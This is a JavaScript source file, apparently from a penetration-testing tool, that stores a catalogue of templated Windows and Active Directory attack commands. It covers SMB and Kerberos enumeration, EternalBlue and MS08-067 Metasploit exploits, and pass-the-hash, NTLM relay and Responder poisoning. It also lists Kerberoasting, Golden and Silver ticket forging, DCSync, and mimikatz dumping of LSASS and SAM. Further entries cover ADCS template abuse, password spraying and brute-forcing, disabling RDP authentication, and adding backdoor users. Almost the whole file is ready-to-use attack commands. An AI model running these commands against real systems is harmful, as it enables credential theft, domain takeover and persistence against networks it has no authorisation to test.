// ============================================================
// NullPath Command Library — Windows / Active Directory
// SMB, AD, Kerberos, RDP, VNC, MSSQL-AD, impacket, BloodHound
// ============================================================

export const windowsCommands = {
  'smb': {
    reconnaissance: [
      { name: 'Nmap SMB scan', cmd: 'nmap -sV -sC -p 139,445 {{target}}', desc: 'SMB service detection', source: 'nmap-docs' },
      { name: 'Nmap SMB scripts', cmd: 'nmap --script smb-* -p 445 {{target}}', desc: 'All SMB NSE scripts', source: 'nmap-docs' },
      { name: 'Nmap SMB vuln scan', cmd: 'nmap --script smb-vuln-* -p 445 {{target}}', desc: 'SMB vulnerability checks (MS17-010, MS08-067, etc.)', source: 'nmap-docs' },
      { name: 'Nmap SMB OS discovery', cmd: 'nmap --script smb-os-discovery -p 445 {{target}}', desc: 'OS and domain detection via SMB', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'smbclient list shares', cmd: 'smbclient -L //{{target}} -N', desc: 'List shares with null session', source: 'hacktricks' },
      { name: 'smbclient auth', cmd: 'smbclient -L //{{target}} -U "{{user}}%{{password}}"', desc: 'List shares with credentials', source: 'hacktricks' },
      { name: 'smbclient connect', cmd: 'smbclient //{{target}}/{{share}} -U "{{user}}%{{password}}"', desc: 'Connect to an SMB share', source: 'hacktricks' },
      { name: 'smbmap shares', cmd: 'smbmap -H {{target}}', desc: 'Map shares with permissions (null session)', source: 'hacktricks' },
      { name: 'smbmap auth', cmd: 'smbmap -H {{target}} -u {{user}} -p {{password}} -d {{domain}}', desc: 'Map shares with credentials', source: 'hacktricks' },
      { name: 'smbmap recursive', cmd: 'smbmap -H {{target}} -u {{user}} -p {{password}} -R {{share}}', desc: 'Recursive share listing', source: 'hacktricks' },
      { name: 'smbmap download', cmd: 'smbmap -H {{target}} -u {{user}} -p {{password}} --download "{{share}}\\{{file}}"', desc: 'Download file from share', source: 'hacktricks' },
      { name: 'enum4linux full', cmd: 'enum4linux -a {{target}}', desc: 'Full SMB/MSRPC enumeration — users, groups, shares, policies', source: 'hacktricks' },
      { name: 'enum4linux-ng', cmd: 'enum4linux-ng -A {{target}}', desc: 'Modern enum4linux rewrite with more features', source: 'hacktricks' },
      { name: 'crackmapexec shares', cmd: 'crackmapexec smb {{target}} -u {{user}} -p {{password}} --shares', desc: 'List shares via CrackMapExec', source: 'hacktricks' },
      { name: 'crackmapexec users', cmd: 'crackmapexec smb {{target}} -u {{user}} -p {{password}} --users', desc: 'List domain users', source: 'hacktricks' },
      { name: 'crackmapexec groups', cmd: 'crackmapexec smb {{target}} -u {{user}} -p {{password}} --groups', desc: 'List domain groups', source: 'hacktricks' },
      { name: 'crackmapexec pass-pol', cmd: 'crackmapexec smb {{target}} -u {{user}} -p {{password}} --pass-pol', desc: 'Get password policy', source: 'hacktricks' },
      { name: 'crackmapexec rid brute', cmd: 'crackmapexec smb {{target}} -u "" -p "" --rid-brute', desc: 'RID cycling via null session', source: 'hacktricks' },
      { name: 'rpcclient null session', cmd: 'rpcclient -U "" -N {{target}}', desc: 'Connect with null session via RPC', source: 'hacktricks' },
      { name: 'rpcclient enum users', cmd: 'rpcclient -U "" -N {{target}} -c "enumdomusers"', desc: 'Enumerate domain users via RPC', source: 'hacktricks' },
      { name: 'rpcclient enum groups', cmd: 'rpcclient -U "" -N {{target}} -c "enumdomgroups"', desc: 'Enumerate domain groups', source: 'hacktricks' },
      { name: 'rpcclient user info', cmd: 'rpcclient -U "" -N {{target}} -c "queryuser {{rid}}"', desc: 'Get user details by RID', source: 'hacktricks' },
      { name: 'rpcclient SID lookup', cmd: 'rpcclient -U "" -N {{target}} -c "lookupnames admin"', desc: 'Lookup SID for a username', source: 'hacktricks' },
      { name: 'impacket-lookupsid', cmd: 'impacket-lookupsid {{domain}}/{{user}}:{{password}}@{{target}}', desc: 'SID brute-force enumeration', source: 'hacktricks' },
      { name: 'SMB signing check', cmd: 'crackmapexec smb {{target}} --gen-relay-list relay.txt', desc: 'Check SMB signing — find relay targets', source: 'hacktricks' },
      { name: 'Nmap SMB signing', cmd: 'nmap --script smb-security-mode -p 445 {{target}}', desc: 'Check SMB signing configuration', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'EternalBlue (MS17-010)', cmd: 'msfconsole -x "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS {{target}}; set LHOST {{lhost}}; run"', desc: 'MS17-010 EternalBlue SMB RCE', source: 'exploit-db', cve: 'CVE-2017-0144' },
      { name: 'EternalBlue check', cmd: 'nmap --script smb-vuln-ms17-010 -p 445 {{target}}', desc: 'Check if target is vulnerable to EternalBlue', source: 'nmap-docs', cve: 'CVE-2017-0144' },
      { name: 'MS08-067', cmd: 'msfconsole -x "use exploit/windows/smb/ms08_067_netapi; set RHOSTS {{target}}; set LHOST {{lhost}}; run"', desc: 'MS08-067 NetAPI RCE (Windows XP/2003)', source: 'exploit-db', cve: 'CVE-2008-4250' },
      { name: 'PSExec', cmd: 'impacket-psexec {{domain}}/{{user}}:{{password}}@{{target}}', desc: 'Remote command execution via SMB service', source: 'hacktricks' },
      { name: 'WMIExec', cmd: 'impacket-wmiexec {{domain}}/{{user}}:{{password}}@{{target}}', desc: 'Remote execution via WMI', source: 'hacktricks' },
      { name: 'SMBExec', cmd: 'impacket-smbexec {{domain}}/{{user}}:{{password}}@{{target}}', desc: 'Remote execution via SMB', source: 'hacktricks' },
      { name: 'ATExec', cmd: 'impacket-atexec {{domain}}/{{user}}:{{password}}@{{target}} "whoami"', desc: 'Remote execution via AT scheduler', source: 'hacktricks' },
      { name: 'Pass-the-Hash PSExec', cmd: 'impacket-psexec {{domain}}/{{user}}@{{target}} -hashes :{{ntlm_hash}}', desc: 'PtH — execute commands with NT hash', source: 'hacktricks' },
      { name: 'CrackMapExec PtH', cmd: 'crackmapexec smb {{target}} -u {{user}} -H {{ntlm_hash}} -d {{domain}}', desc: 'Pass-the-Hash via CrackMapExec', source: 'hacktricks' },
      { name: 'NTLM relay', cmd: 'impacket-ntlmrelayx -t smb://{{target}} -smb2support', desc: 'NTLM relay attack to SMB targets', source: 'hacktricks' },
      { name: 'Responder', cmd: 'responder -I {{interface}} -rdwv', desc: 'Capture NTLM hashes via LLMNR/NBT-NS poisoning', source: 'hacktricks' },
      { name: 'SMB password spray', cmd: 'crackmapexec smb {{target}} -u users.txt -p "{{password}}" --continue-on-success', desc: 'Password spray against SMB', source: 'hacktricks' },
      { name: 'Hydra SMB brute', cmd: 'hydra -L users.txt -P passwords.txt {{target}} smb -t 4', desc: 'SMB brute-force via Hydra', source: 'hacktricks' },
      { name: 'Dump SAM', cmd: 'impacket-secretsdump {{domain}}/{{user}}:{{password}}@{{target}}', desc: 'Dump SAM, LSA secrets, and cached creds', source: 'hacktricks' },
      { name: 'Dump SAM via PtH', cmd: 'impacket-secretsdump {{domain}}/{{user}}@{{target}} -hashes :{{ntlm_hash}}', desc: 'Dump secrets using pass-the-hash', source: 'hacktricks' },
    ],
  },

  'active-directory': {
    reconnaissance: [
      { name: 'Nmap DC scan', cmd: 'nmap -sV -sC -p 53,88,135,139,389,445,636,3268,3269,5985 {{target}}', desc: 'Full domain controller port scan', source: 'nmap-docs' },
      { name: 'Find DC via DNS', cmd: 'nslookup -type=SRV _ldap._tcp.dc._msdcs.{{domain}}', desc: 'Find domain controllers via DNS SRV records', source: 'hacktricks' },
      { name: 'Find DC via SMB', cmd: 'crackmapexec smb {{subnet}}/24', desc: 'Discover DCs and domain info on subnet', source: 'hacktricks' },
    ],
    enumeration: [
      { name: 'BloodHound collection', cmd: 'bloodhound-python -d {{domain}} -u {{user}} -p {{password}} -c All -ns {{dc_ip}}', desc: 'BloodHound data collection — users, groups, sessions, ACLs, trusts', source: 'hacktricks' },
      { name: 'SharpHound', cmd: '.\\SharpHound.exe -c All -d {{domain}}', desc: 'SharpHound data collection from domain-joined host', source: 'hacktricks' },
      { name: 'Get domain info', cmd: 'crackmapexec smb {{dc_ip}} -u {{user}} -p {{password}} --users --groups --pass-pol', desc: 'Domain enumeration via CrackMapExec', source: 'hacktricks' },
      { name: 'PowerView users', cmd: "Import-Module .\\PowerView.ps1; Get-DomainUser | Select SamAccountName,Description", desc: 'PowerView: Enumerate domain users with descriptions', source: 'hacktricks' },
      { name: 'PowerView groups', cmd: 'Get-DomainGroup | Select SamAccountName', desc: 'PowerView: List all domain groups', source: 'hacktricks' },
      { name: 'PowerView DA members', cmd: 'Get-DomainGroupMember "Domain Admins" | Select MemberName', desc: 'PowerView: List Domain Admin members', source: 'hacktricks' },
      { name: 'PowerView computers', cmd: 'Get-DomainComputer | Select DnsHostName,OperatingSystem', desc: 'PowerView: List domain computers', source: 'hacktricks' },
      { name: 'PowerView GPO', cmd: 'Get-DomainGPO | Select DisplayName,GpcFileSysPath', desc: 'PowerView: List Group Policy Objects', source: 'hacktricks' },
      { name: 'PowerView ACLs', cmd: 'Find-InterestingDomainAcl -ResolveGUIDs', desc: 'PowerView: Find interesting ACLs', source: 'hacktricks' },
      { name: 'PowerView SPNs', cmd: 'Get-DomainUser -SPN | Select SamAccountName,ServicePrincipalName', desc: 'PowerView: Find SPN accounts for Kerberoasting', source: 'hacktricks' },
      { name: 'PowerView no-preauth', cmd: "Get-DomainUser -PreauthNotRequired | Select SamAccountName", desc: 'PowerView: Find AS-REP roastable accounts', source: 'hacktricks' },
      { name: 'LDAP domain dump', cmd: 'ldapdomaindump -u "{{domain}}\\\\{{user}}" -p "{{password}}" {{dc_ip}} -o dump/', desc: 'Full domain LDAP dump to HTML/JSON', source: 'hacktricks' },
      { name: 'impacket GetADUsers', cmd: 'impacket-GetADUsers -all -dc-ip {{dc_ip}} {{domain}}/{{user}}:{{password}}', desc: 'Enumerate all AD users via LDAP', source: 'hacktricks' },
      { name: 'impacket FindDelegation', cmd: 'impacket-findDelegation {{domain}}/{{user}}:{{password}} -dc-ip {{dc_ip}}', desc: 'Find delegation configurations', source: 'hacktricks' },
      { name: 'ADRecon', cmd: '.\\ADRecon.ps1 -DomainController {{dc_ip}} -Creds', desc: 'Comprehensive AD reconnaissance report', source: 'hacktricks' },
      { name: 'Net commands enum', cmd: 'net user /domain\nnet group /domain\nnet group "Domain Admins" /domain\nnet accounts /domain', desc: 'Windows net command enumeration', source: 'hacktricks' },
    ],
    exploitation: [
      // Kerberoasting
      { name: 'impacket Kerberoast', cmd: 'impacket-GetUserSPNs {{domain}}/{{user}}:{{password}} -dc-ip {{dc_ip}} -request -outputfile kerberoast.txt', desc: 'Kerberoasting — request TGS tickets for offline cracking', source: 'hacktricks' },
      { name: 'Rubeus Kerberoast', cmd: '.\\Rubeus.exe kerberoast /outfile:kerberoast.txt', desc: 'Kerberoasting from domain-joined host', source: 'hacktricks' },
      { name: 'Crack Kerberos hashes', cmd: 'hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt', desc: 'Crack TGS-REP hashes (Kerberoast)', source: 'hacktricks' },
      // AS-REP Roasting
      { name: 'impacket AS-REP Roast', cmd: 'impacket-GetNPUsers {{domain}}/ -dc-ip {{dc_ip}} -usersfile users.txt -format hashcat -outputfile asrep.txt', desc: 'AS-REP Roasting — get hashes for no-preauth users', source: 'hacktricks' },
      { name: 'Rubeus AS-REP', cmd: '.\\Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt', desc: 'AS-REP Roasting from domain-joined host', source: 'hacktricks' },
      { name: 'Crack AS-REP hashes', cmd: 'hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt', desc: 'Crack AS-REP hashes', source: 'hacktricks' },
      // Pass-the-Ticket
      { name: 'Rubeus Pass-the-Ticket', cmd: '.\\Rubeus.exe ptt /ticket:{{ticket_base64}}', desc: 'Import Kerberos ticket into session', source: 'hacktricks' },
      { name: 'mimikatz PtT', cmd: 'mimikatz.exe "kerberos::ptt {{ticket_file}}" exit', desc: 'Pass-the-Ticket via mimikatz', source: 'hacktricks' },
      { name: 'Export tickets', cmd: 'mimikatz.exe "sekurlsa::tickets /export" exit', desc: 'Export all Kerberos tickets from memory', source: 'hacktricks' },
      // Golden/Silver Ticket
      { name: 'mimikatz Golden Ticket', cmd: 'mimikatz.exe "kerberos::golden /user:Administrator /domain:{{domain}} /sid:{{domain_sid}} /krbtgt:{{krbtgt_hash}} /ptt" exit', desc: 'Forge Golden Ticket (requires krbtgt hash)', source: 'hacktricks' },
      { name: 'impacket Golden Ticket', cmd: 'impacket-ticketer -nthash {{krbtgt_hash}} -domain-sid {{domain_sid}} -domain {{domain}} Administrator', desc: 'Generate Golden Ticket ccache file', source: 'hacktricks' },
      { name: 'Silver Ticket', cmd: 'mimikatz.exe "kerberos::golden /user:Administrator /domain:{{domain}} /sid:{{domain_sid}} /target:{{target_fqdn}} /service:{{service}} /rc4:{{service_hash}} /ptt" exit', desc: 'Forge Silver Ticket for specific service', source: 'hacktricks' },
      // DCSync
      { name: 'mimikatz DCSync', cmd: 'mimikatz.exe "lsadump::dcsync /user:{{domain}}\\\\Administrator" exit', desc: 'DCSync — replicate DC to get password hashes', source: 'hacktricks' },
      { name: 'impacket DCSync', cmd: 'impacket-secretsdump {{domain}}/{{user}}:{{password}}@{{dc_ip}} -just-dc', desc: 'DCSync via secretsdump — dump all domain hashes', source: 'hacktricks' },
      { name: 'DCSync krbtgt', cmd: 'impacket-secretsdump {{domain}}/{{user}}:{{password}}@{{dc_ip}} -just-dc-user krbtgt', desc: 'DCSync specifically for krbtgt hash (Golden Ticket)', source: 'hacktricks' },
      // ADCS (Certipy)
      { name: 'Certipy find templates', cmd: 'certipy find -u {{user}}@{{domain}} -p {{password}} -dc-ip {{dc_ip}} -stdout -vulnerable', desc: 'Find vulnerable ADCS templates', source: 'hacktricks' },
      { name: 'Certipy ESC1', cmd: 'certipy req -u {{user}}@{{domain}} -p {{password}} -dc-ip {{dc_ip}} -target {{ca_server}} -template {{template}} -upn administrator@{{domain}}', desc: 'ESC1 — Request cert as another user (Subject Alt Name)', source: 'hacktricks' },
      { name: 'Certipy auth', cmd: 'certipy auth -pfx administrator.pfx -dc-ip {{dc_ip}}', desc: 'Authenticate with forged certificate — get NT hash', source: 'hacktricks' },
      { name: 'Certipy ESC4', cmd: 'certipy template -u {{user}}@{{domain}} -p {{password}} -dc-ip {{dc_ip}} -template {{template}} -save-old', desc: 'ESC4 — Modify vulnerable template', source: 'hacktricks' },
      // Constrained/Unconstrained Delegation
      { name: 'Find unconstrained', cmd: "Get-DomainComputer -Unconstrained | Select DnsHostName", desc: 'Find unconstrained delegation computers', source: 'hacktricks' },
      { name: 'Find constrained', cmd: "Get-DomainUser -TrustedToAuth | Select SamAccountName,msds-allowedtodelegateto", desc: 'Find constrained delegation users', source: 'hacktricks' },
      { name: 'impacket S4U', cmd: 'impacket-getST -spn {{target_spn}} -impersonate Administrator {{domain}}/{{user}}:{{password}} -dc-ip {{dc_ip}}', desc: 'Constrained delegation abuse via S4U2Self + S4U2Proxy', source: 'hacktricks' },
      // Credential dumping
      { name: 'mimikatz logonpasswords', cmd: 'mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit', desc: 'Dump LSASS — cleartext passwords, hashes, tickets', source: 'hacktricks' },
      { name: 'mimikatz SAM', cmd: 'mimikatz.exe "privilege::debug" "lsadump::sam" exit', desc: 'Dump SAM database', source: 'hacktricks' },
      { name: 'mimikatz LSA', cmd: 'mimikatz.exe "privilege::debug" "lsadump::lsa /patch" exit', desc: 'Dump LSA secrets', source: 'hacktricks' },
      { name: 'impacket secretsdump local', cmd: 'impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL', desc: 'Offline SAM dump with registry hives', source: 'hacktricks' },
      { name: 'Registry SAM dump', cmd: 'reg save HKLM\\SAM sam.hiv\nreg save HKLM\\SYSTEM system.hiv\nreg save HKLM\\SECURITY security.hiv', desc: 'Save registry hives for offline extraction', source: 'hacktricks' },
      { name: 'CrackMapExec lsassy', cmd: 'crackmapexec smb {{target}} -u {{user}} -p {{password}} -M lsassy', desc: 'Dump LSASS via CrackMapExec lsassy module', source: 'hacktricks' },
      // Password spray
      { name: 'Password spray (kerbrute)', cmd: 'kerbrute passwordspray -d {{domain}} --dc {{dc_ip}} users.txt "{{password}}"', desc: 'Kerberos password spray — no lockout events in logs', source: 'hacktricks' },
      { name: 'Password spray (CME)', cmd: 'crackmapexec smb {{dc_ip}} -u users.txt -p "{{password}}" --no-bruteforce --continue-on-success', desc: 'SMB password spray via CrackMapExec', source: 'hacktricks' },
      // Lateral movement
      { name: 'Evil-WinRM', cmd: 'evil-winrm -i {{target}} -u {{user}} -p {{password}}', desc: 'WinRM shell (port 5985/5986)', source: 'hacktricks' },
      { name: 'Evil-WinRM PtH', cmd: 'evil-winrm -i {{target}} -u {{user}} -H {{ntlm_hash}}', desc: 'WinRM with pass-the-hash', source: 'hacktricks' },
      { name: 'RDP via xfreerdp', cmd: 'xfreerdp /u:{{user}} /p:{{password}} /v:{{target}} /cert:ignore /dynamic-resolution', desc: 'Remote Desktop connection', source: 'hacktricks' },
      { name: 'RDP PtH', cmd: 'xfreerdp /u:{{user}} /pth:{{ntlm_hash}} /v:{{target}} /cert:ignore', desc: 'RDP with pass-the-hash (requires Restricted Admin)', source: 'hacktricks' },
      // GPO abuse
      { name: 'SharpGPOAbuse', cmd: '.\\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount {{user}} --GPOName "{{gpo_name}}"', desc: 'Abuse writable GPO to add local admin', source: 'hacktricks' },
      // DACL abuse
      { name: 'PowerView ForceChangePassword', cmd: "$cred = ConvertTo-SecureString 'NewP@ssw0rd' -AsPlainText -Force\nSet-DomainUserPassword -Identity {{target_user}} -AccountPassword $cred", desc: 'Change user password via ForceChangePassword ACL', source: 'hacktricks' },
      { name: 'PowerView GenericAll AddMember', cmd: 'Add-DomainGroupMember -Identity "Domain Admins" -Members {{user}}', desc: 'Add self to group via GenericAll on group', source: 'hacktricks' },
      { name: 'PowerView GenericWrite SPN', cmd: 'Set-DomainObject -Identity {{target_user}} -SET @{serviceprincipalname=\'nonexistent/YOUHAVEBEENOWNED\'}', desc: 'Set SPN for Kerberoasting via GenericWrite', source: 'hacktricks' },
      { name: 'PowerView WriteDACL', cmd: 'Add-DomainObjectAcl -TargetIdentity {{target_user}} -PrincipalIdentity {{user}} -Rights All', desc: 'Grant full control via WriteDACL', source: 'hacktricks' },
    ],
  },

  'rdp': {
    reconnaissance: [
      { name: 'Nmap RDP scan', cmd: 'nmap -sV -sC -p 3389 {{target}}', desc: 'RDP service detection', source: 'nmap-docs' },
      { name: 'Nmap RDP enum', cmd: 'nmap --script rdp-enum-encryption,rdp-ntlm-info -p 3389 {{target}}', desc: 'RDP encryption and NTLM info', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'Hydra RDP brute', cmd: 'hydra -L users.txt -P passwords.txt {{target}} rdp -t 4', desc: 'RDP brute-force', source: 'hacktricks' },
      { name: 'CrackMapExec RDP', cmd: 'crackmapexec rdp {{target}} -u {{user}} -p {{password}}', desc: 'RDP authentication check', source: 'hacktricks' },
      { name: 'xfreerdp connect', cmd: 'xfreerdp /u:{{user}} /p:{{password}} /v:{{target}} /cert:ignore /dynamic-resolution +clipboard', desc: 'RDP connection with clipboard sharing', source: 'hacktricks' },
      { name: 'rdesktop connect', cmd: 'rdesktop -u {{user}} -p {{password}} {{target}}', desc: 'RDP via rdesktop', source: 'hacktricks' },
      { name: 'BlueKeep check', cmd: 'nmap --script rdp-vuln-ms12-020 -p 3389 {{target}}', desc: 'Check for BlueKeep (CVE-2019-0708)', source: 'nmap-docs', cve: 'CVE-2019-0708' },
      { name: 'Enable RDP remotely', cmd: "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f", desc: 'Enable RDP on target (requires admin)', source: 'hacktricks' },
      { name: 'Disable NLA', cmd: "reg add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\\WinStations\\RDP-Tcp\" /v UserAuthentication /t REG_DWORD /d 0 /f", desc: 'Disable Network Level Authentication', source: 'hacktricks' },
      { name: 'Add RDP user', cmd: 'net user {{user}} {{password}} /add\nnet localgroup "Remote Desktop Users" {{user}} /add', desc: 'Create user and add to RDP group', source: 'hacktricks' },
    ],
  },

  'vnc': {
    reconnaissance: [
      { name: 'Nmap VNC scan', cmd: 'nmap -sV -sC -p 5900-5910 {{target}}', desc: 'VNC service detection on common ports', source: 'nmap-docs' },
      { name: 'Nmap VNC info', cmd: 'nmap --script vnc-info -p 5900 {{target}}', desc: 'VNC server information', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'Hydra VNC brute', cmd: 'hydra -P /usr/share/wordlists/rockyou.txt {{target}} vnc -t 4', desc: 'VNC password brute-force', source: 'hacktricks' },
      { name: 'Nmap VNC brute', cmd: 'nmap --script vnc-brute -p 5900 {{target}}', desc: 'VNC brute-force via Nmap', source: 'nmap-docs' },
      { name: 'vncviewer connect', cmd: 'vncviewer {{target}}:5900', desc: 'Connect to VNC server', source: 'hacktricks' },
      { name: 'TightVNC password decrypt', cmd: "echo '{{encrypted_password}}' | xxd -r -p | openssl enc -des-cbc --nopad --nosalt -K e84ad660c4721ae0 -iv 0000000000000000 -d", desc: 'Decrypt VNC password from registry/config', source: 'hacktricks' },
      { name: 'UltraVNC password location', cmd: 'type C:\\Program Files\\UltraVNC\\ultravnc.ini | findstr passwd', desc: 'Find UltraVNC password hash', source: 'hacktricks' },
      { name: 'RealVNC reg password', cmd: 'reg query HKLM\\SOFTWARE\\RealVNC\\WinVNC4 /v password', desc: 'Extract RealVNC password from registry', source: 'hacktricks' },
    ],
  },

  'kerberos': {
    reconnaissance: [
      { name: 'Nmap Kerberos', cmd: 'nmap -sV -p 88 {{target}}', desc: 'Kerberos service detection', source: 'nmap-docs' },
      { name: 'Nmap Kerberos enum', cmd: 'nmap --script krb5-enum-users --script-args="krb5-enum-users.realm={{domain}}" -p 88 {{target}}', desc: 'Kerberos user enumeration', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'kerbrute user enum', cmd: 'kerbrute userenum -d {{domain}} --dc {{dc_ip}} /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt', desc: 'Kerberos user enumeration via pre-auth', source: 'hacktricks' },
      { name: 'kerbrute password spray', cmd: 'kerbrute passwordspray -d {{domain}} --dc {{dc_ip}} users.txt "{{password}}"', desc: 'Kerberos password spray', source: 'hacktricks' },
      { name: 'kerbrute brute-force', cmd: 'kerbrute bruteuser -d {{domain}} --dc {{dc_ip}} passwords.txt {{user}}', desc: 'Kerberos brute-force single user', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Kerberoasting (impacket)', cmd: 'impacket-GetUserSPNs {{domain}}/{{user}}:{{password}} -dc-ip {{dc_ip}} -request', desc: 'Request TGS tickets for SPN accounts', source: 'hacktricks' },
      { name: 'AS-REP Roasting', cmd: 'impacket-GetNPUsers {{domain}}/ -dc-ip {{dc_ip}} -usersfile users.txt -format hashcat', desc: 'Get AS-REP hashes for accounts without pre-auth', source: 'hacktricks' },
      { name: 'Crack Kerberos 5 TGS', cmd: 'hashcat -m 13100 tgs_hashes.txt /usr/share/wordlists/rockyou.txt', desc: 'Crack Kerberoast TGS-REP hashes (type 23)', source: 'hacktricks' },
      { name: 'Crack Kerberos 5 TGS AES', cmd: 'hashcat -m 19700 tgs_hashes_aes.txt /usr/share/wordlists/rockyou.txt', desc: 'Crack TGS-REP AES256 hashes', source: 'hacktricks' },
      { name: 'Crack AS-REP', cmd: 'hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt', desc: 'Crack AS-REP hashes', source: 'hacktricks' },
      { name: 'impacket getTGT', cmd: 'impacket-getTGT {{domain}}/{{user}}:{{password}} -dc-ip {{dc_ip}}', desc: 'Request TGT for authentication', source: 'hacktricks' },
      { name: 'Use ccache ticket', cmd: 'export KRB5CCNAME=/path/to/ticket.ccache\nimpacket-psexec {{domain}}/{{user}}@{{target}} -k -no-pass', desc: 'Use Kerberos ticket for authentication', source: 'hacktricks' },
    ],
  },

  'telnet': {
    reconnaissance: [
      { name: 'Nmap Telnet scan', cmd: 'nmap -sV -sC -p 23 {{target}}', desc: 'Telnet service detection', source: 'nmap-docs' },
      { name: 'Banner grab', cmd: 'nc -vn {{target}} 23', desc: 'Telnet banner grab', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Hydra Telnet brute', cmd: 'hydra -L users.txt -P passwords.txt {{target}} telnet -t 4', desc: 'Telnet brute-force', source: 'hacktricks' },
      { name: 'Nmap Telnet brute', cmd: 'nmap --script telnet-brute -p 23 {{target}}', desc: 'Telnet brute-force via Nmap', source: 'nmap-docs' },
      { name: 'Connect', cmd: 'telnet {{target}} 23', desc: 'Connect to Telnet service', source: 'hacktricks' },
    ],
  },
};
